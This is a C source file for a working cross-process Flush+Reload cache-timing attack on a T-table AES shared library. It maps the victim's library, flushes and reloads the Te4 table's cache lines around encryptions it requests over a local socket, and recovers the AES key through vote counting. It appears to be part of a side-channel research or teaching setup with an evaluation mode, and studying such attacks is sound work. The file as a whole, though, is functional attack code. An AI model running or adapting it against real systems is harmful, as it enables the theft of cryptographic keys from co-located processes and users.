// Cross-process Flush+Reload attack on T-table AES.
//
// The attacker is an unprivileged process that:
//   1. maps the same AES shared library as the victim (dlopen), so the
//      physical pages of Te4 are shared with it
//   2. sends random plaintexts to the victim's encryption service
//   3. around every encryption flushes the 16 cache lines of Te4 and then
//      times a reload of each one to see which lines the victim used
//   4. turns "line not used" + ciphertext into votes against key guesses
//      and recovers the last round key, then the AES key
//
// Usage: attacker [options]
//   -l <lib.so>     library the victim uses (default build/libaes_ttable.so)
//   -s <path>       victim socket (default /tmp/aes_victim.sock)
//   -n <count>      max number of encryptions (default 100000)
//   -c <cpu>        CPU to run the attacker on (default: don't pin)
//   -v <cpu>        CPU of the victim, used for calibration (default: any)
//   -t <cycles>     hit threshold, skips calibration
//   -m <margin>     stop when every key byte wins by this many votes
//                   (default 20, 0 = always run all -n encryptions)
//   -p <count>      print progress every <count> encryptions
//   -o <file>       write a histogram of all reload times (CSV)
//   -k <key-hex>    real key, ONLY for the evaluation output (number of
//                   correct bytes). The attack itself never uses it.

#define _GNU_SOURCE
#include "aes_inverse.h"
#include "flush_reload.h"
#include "key_recovery.h"
#include "protocol.h"

#include <dlfcn.h>
#include <errno.h>
#include <sched.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/random.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <time.h>
#include <unistd.h>

struct options {
    const char *lib_path;
    const char *socket_path;
    long max_encryptions;
    int attacker_cpu;
    int victim_cpu;
    long threshold;
    long stop_margin;
    long progress_every;
    const char *histogram_path;
    int has_check_key;
    uint8_t check_key[16];
};

#define HIST_MAX 1024

// Reload the lines in a scrambled order. Going 0, 1, 2, ... would let the
// hardware prefetcher load the next line by itself and fake a hit.
static const int probe_order[TE4_LINES] = {
    3, 11, 6, 14, 0, 9, 13, 5, 1, 15, 8, 2, 12, 7, 10, 4,
};

static uint64_t rng_state;

static uint64_t rng_next(void)
{
    // xorshift64*, plenty for random plaintexts
    rng_state ^= rng_state >> 12;
    rng_state ^= rng_state << 25;
    rng_state ^= rng_state >> 27;
    return rng_state * 0x2545f4914f6cdd1dULL;
}

static int parse_hex_key(const char *hex, uint8_t key[16])
{
    if (strlen(hex) != 32)
        return -1;
    for (int i = 0; i < 16; i++) {
        unsigned int byte;
        if (sscanf(hex + 2 * i, "%2x", &byte) != 1)
            return -1;
        key[i] = (uint8_t)byte;
    }
    return 0;
}

static void print_hex(const uint8_t *buf, int len)
{
    for (int i = 0; i < len; i++)
        printf("%02x", buf[i]);
}

static int count_equal(const uint8_t *a, const uint8_t *b, int len)
{
    int n = 0;
    for (int i = 0; i < len; i++)
        n += a[i] == b[i];
    return n;
}

static int pin_to_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}

static int connect_to_victim(const char *path)
{
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    struct sockaddr_un addr = { .sun_family = AF_UNIX };

    if (fd < 0)
        return -1;
    strncpy(addr.sun_path, path, sizeof(addr.sun_path) - 1);
    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static int encrypt_remote(int fd, const uint8_t in[16], uint8_t out[16])
{
    size_t done = 0;

    while (done < 16) {
        ssize_t n = write(fd, in + done, 16 - done);
        if (n < 0 && errno == EINTR)
            continue;
        if (n <= 0)
            return -1;
        done += (size_t)n;
    }
    done = 0;
    while (done < 16) {
        ssize_t n = read(fd, out + done, 16 - done);
        if (n < 0 && errno == EINTR)
            continue;
        if (n <= 0)
            return -1;
        done += (size_t)n;
    }
    return 0;
}

static void parse_options(int argc, char **argv, struct options *opt)
{
    int c;

    opt->lib_path = "build/libaes_ttable.so";
    opt->socket_path = DEFAULT_SOCKET_PATH;
    opt->max_encryptions = 100000;
    opt->attacker_cpu = -1;
    opt->victim_cpu = -1;
    opt->threshold = -1;
    opt->stop_margin = 20;
    opt->progress_every = 0;
    opt->histogram_path = NULL;
    opt->has_check_key = 0;

    while ((c = getopt(argc, argv, "l:s:n:c:v:t:m:p:o:k:")) != -1) {
        switch (c) {
        case 'l': opt->lib_path = optarg; break;
        case 's': opt->socket_path = optarg; break;
        case 'n': opt->max_encryptions = atol(optarg); break;
        case 'c': opt->attacker_cpu = atoi(optarg); break;
        case 'v': opt->victim_cpu = atoi(optarg); break;
        case 't': opt->threshold = atol(optarg); break;
        case 'm': opt->stop_margin = atol(optarg); break;
        case 'p': opt->progress_every = atol(optarg); break;
        case 'o': opt->histogram_path = optarg; break;
        case 'k':
            if (parse_hex_key(optarg, opt->check_key) != 0) {
                fprintf(stderr, "-k: key must be 32 hex characters\n");
                exit(2);
            }
            opt->has_check_key = 1;
            break;
        default:
            fprintf(stderr, "see the comment at the top of attacker.c for options\n");
            exit(2);
        }
    }
}

static void report(const struct options *opt, const key_recovery *kr,
                   const uint8_t true_k10[16], double seconds)
{
    uint8_t k10[16];

    kr_best_key(kr, k10);

    printf("progress: encryptions=%lu margin=%u time=%.2fs",
           (unsigned long)kr->encryptions, kr_min_margin(kr), seconds);
    if (opt->has_check_key)
        printf(" correct_bytes=%d/16", count_equal(k10, true_k10, 16));
    printf("\n");
    fflush(stdout);
}

int main(int argc, char **argv)
{
    struct options opt;
    parse_options(argc, argv, &opt);

    // 1. Map the victim's library and find Te4 in it
    void *handle = dlopen(opt.lib_path, RTLD_NOW | RTLD_LOCAL);
    if (!handle) {
        fprintf(stderr, "dlopen: %s\n", dlerror());
        return 1;
    }
    const uint8_t *te4 = dlsym(handle, "Te4");
    if (!te4) {
        fprintf(stderr, "%s has no Te4 table, nothing to monitor\n", opt.lib_path);
        return 1;
    }

    if (opt.attacker_cpu >= 0 && pin_to_cpu(opt.attacker_cpu) != 0)
        perror("sched_setaffinity");

    // 2. Hit/miss threshold for this machine
    fr_calibration cal = { 0 };
    if (opt.threshold > 0) {
        cal.threshold = (uint64_t)opt.threshold;
    } else if (fr_calibrate(&cal, opt.victim_cpu) != 0) {
        fprintf(stderr, "calibration failed\n");
        return 1;
    }
    printf("[attacker] library: %s, Te4 at %p\n", opt.lib_path, (const void *)te4);
    printf("[attacker] calibration: hit %lu cycles, miss %lu cycles, threshold %lu\n",
           (unsigned long)cal.hit_median, (unsigned long)cal.miss_median,
           (unsigned long)cal.threshold);

    // 3. Talk to the victim
    int fd = connect_to_victim(opt.socket_path);
    if (fd < 0) {
        perror("connect to victim");
        return 1;
    }

    if (getrandom(&rng_state, sizeof(rng_state), 0) != sizeof(rng_state) || rng_state == 0)
        rng_state = 0x9e3779b97f4a7c15ULL ^ (uint64_t)time(NULL);

    uint8_t true_k10[16] = { 0 };
    if (opt.has_check_key)
        aes128_last_round_key(opt.check_key, true_k10);

    key_recovery *kr = malloc(sizeof(*kr));
    uint64_t line_used_count[TE4_LINES] = { 0 };
    static uint64_t histogram[HIST_MAX];
    struct timespec start, now;
    kr_init(kr);
    clock_gettime(CLOCK_MONOTONIC, &start);

    for (long n = 1; n <= opt.max_encryptions; n++) {
        uint8_t plain[16], cipher[16];
        uint64_t r0 = rng_next(), r1 = rng_next();
        memcpy(plain, &r0, 8);
        memcpy(plain + 8, &r1, 8);

        // Flush
        for (int line = 0; line < TE4_LINES; line++)
            fr_flush(te4 + line * CACHE_LINE_SIZE);

        // Let the victim encrypt
        if (encrypt_remote(fd, plain, cipher) != 0) {
            fprintf(stderr, "victim closed the connection\n");
            break;
        }

        // Reload
        uint16_t used = 0;
        for (int i = 0; i < TE4_LINES; i++) {
            int line = probe_order[i];
            uint64_t t = fr_probe(te4 + line * CACHE_LINE_SIZE);
            histogram[t < HIST_MAX ? t : HIST_MAX - 1]++;
            if (t < cal.threshold) {
                used |= (uint16_t)(1u << line);
                line_used_count[line]++;
            }
        }

        kr_add(kr, cipher, used);

        int stop = opt.stop_margin > 0 && n % 100 == 0 &&
                   kr_min_margin(kr) >= (uint32_t)opt.stop_margin;

        if ((opt.progress_every > 0 && n % opt.progress_every == 0) || stop) {
            clock_gettime(CLOCK_MONOTONIC, &now);
            double seconds = (double)(now.tv_sec - start.tv_sec) +
                             (double)(now.tv_nsec - start.tv_nsec) / 1e9;
            report(&opt, kr, true_k10, seconds);
        }
        if (stop)
            break;
    }

    clock_gettime(CLOCK_MONOTONIC, &now);
    double seconds = (double)(now.tv_sec - start.tv_sec) +
                     (double)(now.tv_nsec - start.tv_nsec) / 1e9;

    // 4. Result
    uint8_t k10[16], key[16];
    kr_best_key(kr, k10);
    aes128_key_from_last_round_key(k10, key);

    double used_rate = 0;
    for (int line = 0; line < TE4_LINES; line++)
        used_rate += (double)line_used_count[line];
    used_rate /= (double)kr->encryptions * TE4_LINES;

    printf("[attacker] encryptions: %lu in %.2f s\n", (unsigned long)kr->encryptions, seconds);
    printf("[attacker] lines seen as used: %.1f%% (no leak would be 100%%)\n", 100.0 * used_rate);
    printf("[attacker] min vote margin: %u\n", kr_min_margin(kr));
    printf("[attacker] last round key: ");
    print_hex(k10, 16);
    printf("\n[attacker] recovered key:  ");
    print_hex(key, 16);
    printf("\n");

    int success = 0;
    if (opt.has_check_key) {
        success = memcmp(key, opt.check_key, 16) == 0;
        printf("[eval] real key:           ");
        print_hex(opt.check_key, 16);
        printf("\n[eval] correct bytes of last round key: %d/16 -> %s\n",
               count_equal(k10, true_k10, 16), success ? "KEY RECOVERED" : "attack failed");
    }

    if (opt.histogram_path) {
        FILE *f = fopen(opt.histogram_path, "w");
        if (f) {
            fprintf(f, "cycles,count\n");
            for (int t = 0; t < HIST_MAX; t++)
                if (histogram[t])
                    fprintf(f, "%d,%lu\n", t, (unsigned long)histogram[t]);
            fclose(f);
        }
    }

    close(fd);
    free(kr);
    dlclose(handle);
    return opt.has_check_key ? !success : 0;
}
